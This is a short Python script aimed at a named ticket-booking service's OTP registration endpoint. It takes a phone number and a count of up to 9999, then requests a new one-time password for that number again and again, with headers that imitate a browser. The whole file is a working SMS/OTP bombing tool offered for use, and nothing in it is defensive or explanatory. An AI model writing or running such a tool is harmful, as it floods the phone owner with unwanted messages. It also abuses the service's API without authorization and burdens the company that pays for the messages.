import requests
import time

BASE_URL = "https://securedapi.confirmtkt.com/api/platform/register"
MAX_CALLS = 9999        # safety limit
DELAY_SECONDS = 2    # delay between requests

def main():
    mobile_number = input("Enter mobile number (with country code if required): ").strip()

    try:
        count = int(input(f"How many times to call the API? (max {MAX_CALLS}): "))
    except ValueError:
        print("Invalid number.")
        return

    if count < 1 or count > MAX_CALLS:
        print(f"Please enter a number between 1 and {MAX_CALLS}.")
        return

    # Add headers to mimic a browser request
    headers = {
        'User-Agent': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': 'application/json, text/plain, */*',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate, br',
        'Connection': 'keep-alive',
        'Referer': 'https://www.confirmtkt.com/',
        'Origin': 'https://www.confirmtkt.com'
    }

    for i in range(count):
        params = {
            "newOtp": "true",
            "mobileNumber": mobile_number
        }

        try:
            response = requests.get(BASE_URL, params=params, headers=headers, timeout=10)
            print(f"[{i+1}/{count}] Status: {response.status_code}")
            print("Response:", response.text)
        except requests.RequestException as e:
            print(f"[{i+1}/{count}] Request failed:", e)

        if i < count - 1:
            time.sleep(DELAY_SECONDS)

if __name__ == "__main__":
    main()

